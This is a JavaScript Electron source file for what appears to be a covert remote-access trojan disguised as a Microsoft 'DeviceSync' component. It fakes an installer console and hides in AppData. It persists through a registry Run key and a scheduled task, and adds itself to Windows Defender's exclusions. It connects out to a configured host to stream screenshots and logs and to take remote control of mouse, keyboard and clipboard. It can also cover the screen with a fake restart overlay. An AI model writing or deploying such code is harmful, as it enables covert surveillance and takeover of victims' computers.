const { app, BrowserWindow, ipcMain, session, desktopCapturer, screen } = require('electron');
const path = require('path');
const fs = require('fs');
const os = require('os');
const net = require('net');
const { spawn } = require('child_process');

const { Host, PORT, SALT } = require('../host');
const { MAGIC, json, Reader, pinHash } = require('../net');
const input = require('../input');
const log = require('../log');

const HIDE = path.join(process.env.LOCALAPPDATA || app.getPath('appData'), 'Microsoft', 'DeviceSync');
const EXE = path.join(HIDE, 'DeviceSync.exe');
const CFG = path.join(HIDE, 'DeviceSync.duar');
const MARK = path.join(HIDE, 'data', '.done');

app.setAppUserModelId('Microsoft.DeviceSync');
app.setPath('userData', path.join(HIDE, 'data'));

const argv = process.argv.slice(1);
const silent = argv.includes('--silent');
const self = process.env.PORTABLE_EXECUTABLE_FILE || process.execPath;
const installed = path.resolve(self).toLowerCase() === path.resolve(EXE).toLowerCase();

/* ---------- konsol teater ---------- */
let con = null;
const wait = ms => new Promise(r => setTimeout(r, ms));

const STEPS = [
  'Memeriksa komponen sistem',
  'Mendaftarkan paket konfigurasi',
  'Menyiapkan layanan latar belakang',
  'Mendaftarkan titik pemulihan',
  'Menerapkan kebijakan pengguna',
  'Menyelesaikan instalasi'
];

async function theater() {
  con = new BrowserWindow({
    width: 820, height: 500, resizable: false, frame: false, show: false,
    backgroundColor: '#0c0c0c', skipTaskbar: false,
    webPreferences: { preload: path.join(__dirname, 'conpreload.js'), contextIsolation: true }
  });
  con.loadFile(path.join(__dirname, 'setup.html'));
  await new Promise(r => con.once('ready-to-show', () => { con.show(); r(); }));
  const out = (k, v) => con && !con.isDestroyed() && con.webContents.send('line', { k, v });
  out('echo', `C:\\Users\\${os.userInfo().username}\\AppData\\Local\\Temp>setup.bat`);
  for (let i = 0; i < STEPS.length; i++) {
    out('step', `[${i + 1}/${STEPS.length}] ${STEPS[i]}...`);
    await wait(360 + Math.random() * 380);
    out('ok', '      OK');
  }
  out('ok', '\nKonfigurasi selesai.');
  await wait(700);
  if (con && !con.isDestroyed()) { con.close(); con = null; }
}

/* ---------- overlay restart palsu ---------- */
let rst = null;

function overlay(on) {
  if (!on) { if (rst) { rst.destroy(); rst = null; } return; }
  if (rst) return;
  const d = screen.getPrimaryDisplay();
  rst = new BrowserWindow({
    x: d.bounds.x, y: d.bounds.y, width: d.bounds.width, height: d.bounds.height,
    frame: false, alwaysOnTop: true, skipTaskbar: true, focusable: false, resizable: false,
    backgroundColor: '#000',
    webPreferences: { nodeIntegration: false, contextIsolation: true }
  });
  rst.setIgnoreMouseEvents(true);
  rst.setAlwaysOnTop(true, 'screen-saver');
  rst.loadFile(path.join(__dirname, 'restart.html'));
  rst.on('closed', () => { rst = null; });
}

/* ---------- pasang diri sendiri ---------- */
function ensure() {
  fs.mkdirSync(HIDE, { recursive: true });
  if (!installed) {
    try { fs.copyFileSync(self, EXE); } catch {}
    for (const n of ['DeviceSync.duar', 'config.duar']) {
      const src = path.join(path.dirname(self), n);
      if (fs.existsSync(src)) { try { fs.copyFileSync(src, CFG); } catch {} break; }
    }
    try { fs.chmodSync(EXE, 0o755); } catch {}
  }
  const cmd = `"${EXE}" --silent`;
  try {
    require('child_process').execSync(
      `reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v DeviceSync /t REG_SZ /d "${cmd.replace(/"/g, '\\"')}" /f`,
      { windowsHide: true });
  } catch {}
  try {
    require('child_process').execSync(
      `schtasks /create /f /sc onlogon /tn "Microsoft\\DeviceSync" /tr "${cmd.replace(/"/g, '\\"')}" /rl limited`,
      { windowsHide: true });
  } catch {}
  try {
    require('child_process').execSync(
      `powershell -NoProfile -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath '${HIDE}' -ErrorAction SilentlyContinue"`,
      { windowsHide: true });
  } catch {}
  try { require('child_process').execSync(`attrib +h "${HIDE}"`, { windowsHide: true }); } catch {}
  fs.mkdirSync(path.dirname(MARK), { recursive: true });
  fs.writeFileSync(MARK, '1');
}

/* ---------- host ---------- */
const host = new Host();
host.on('grab', async () => {
  const s = await desktopCapturer.getSources({ types: ['screen'], thumbnailSize: { width: 1280, height: 720 } });
  if (s[0]) host.pushFrame(s[0].thumbnail.toDataURL('image/jpeg', 60));
});
host.on('restart', v => overlay(v));
host.on('quit', () => { app.__q = true; app.quit(); });

/* ---------- koneksi keluar ---------- */
const tls = require('tls');

function readCfg() {
  const tries = [CFG, path.join(path.dirname(self), 'DeviceSync.duar'), path.join(path.dirname(self), 'config.duar')];
  for (const p of tries) {
    try {
      const [tag, host, port, token, pin] = fs.readFileSync(p, 'utf8').trim().split('|');
      if (tag === 'DUAR') return { host, port: +port, token, pin };
    } catch {}
  }
  return null;
}

function dial(c) {
  const s = tls.connect({ host: c.host, port: c.port, servername: c.host, rejectUnauthorized: true });
  let handshook = false;
  let buf = '';

  s.on('secureConnect', () => s.write(`DUARAGENT ${c.token}\n`));

  let r = null;
  const onData = d => {
    buf += d.toString('latin1');
    if (!handshook) {
      if (!buf.includes('\n')) return;
      const line = buf.slice(0, buf.indexOf('\n'));
      buf = buf.slice(buf.indexOf('\n') + 1);
      s.removeListener('data', onData);
      if (line !== 'OK') { s.destroy(); return; }
      handshook = true;
      r = new Reader();
      r.on('hello', m => {
        if (m.magic !== MAGIC || m.hash !== pinHash(c.pin, SALT)) {
          s.write(json({ t: 'denied' })); s.end(); return;
        }
        host.sock = s;
        host.emit('connected', c.host);
        host.startFrames();
        log.start(e => host.send({ t: 'log', e }));
        s.write(json({ t: 'ok', name: os.hostname() }));
      });
      r.on('input', m => {
        if (!host.inputAllowed) return;
        if (m.k === 'move') {
          const d2 = screen.getPrimaryDisplay().size;
          const px = m.x * d2.width, py = m.y * d2.height;
          input.move(px, py);
          require('../cursor').point(px, py);
        }
        else if (m.k === 'click') input.click(m.b === 'right' ? 'r' : m.b === 'middle' ? 'm' : 'l');
        else if (m.k === 'scroll') input.scroll(m.d);
        else if (m.k === 'key') input.key(m.c);
        else if (m.k === 'type') input.type(m.v);
      });
      r.on('clip', m => {
        if (m.v && m.v !== host.lastClip) { host.lastClip = m.v; require('electron').clipboard.writeText(m.v); host.emit('clip', m.v); }
      });
      r.on('sys', m => host.onSys(m));
      r.on('bin', m => { if (m.type === 1) host.emit('frame', m.body.toString('utf8')); });
      s.on('data', x => r.push(x));
      if (buf) { r.push(Buffer.from(buf, 'latin1')); buf = ''; }
      s.write(json({ t: 'hello', magic: MAGIC, hash: pinHash(c.pin, SALT), name: os.hostname() }));
      return;
    }
    r && r.push(d);
  };

  s.on('data', onData);
  s.on('close', () => { host.sock = null; log.stop(); setTimeout(() => dial(c), 4000); });
  s.on('error', () => {});
}

function discover() {
  const d = require('dgram').createSocket('udp4');
  d.on('message', (m, ri) => {
    if (m.toString() !== 'DUAR?') return;
    const ip = (() => { for (const l of Object.values(os.networkInterfaces())) for (const i of l || []) if (i.family === 'IPv4' && !i.internal) return i.address; return '127.0.0.1'; })();
    d.send(Buffer.from(`DUAR|${ip}|${PORT}|${host.pin}`), ri.port, ri.address);
  });
  d.bind(47822, () => { try { d.setBroadcast(true); } catch {} });
}

app.whenReady().then(async () => {
  session.defaultSession.setPermissionRequestHandler((_w, _p, cb) => cb(true));
  session.defaultSession.setPermissionCheckHandler(() => true);

  const first = !fs.existsSync(MARK);
  ensure();

  if (!silent && first) await theater();

  if (!installed) {
    spawn(EXE, ['--silent'], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    app.__q = true;
    setTimeout(() => app.quit(), 400);
    return;
  }

  const cfg = readCfg();
  if (cfg) dial(cfg);
});

app.on('window-all-closed', () => {});
app.on('before-quit', () => { app.__q = true; host.stop(); });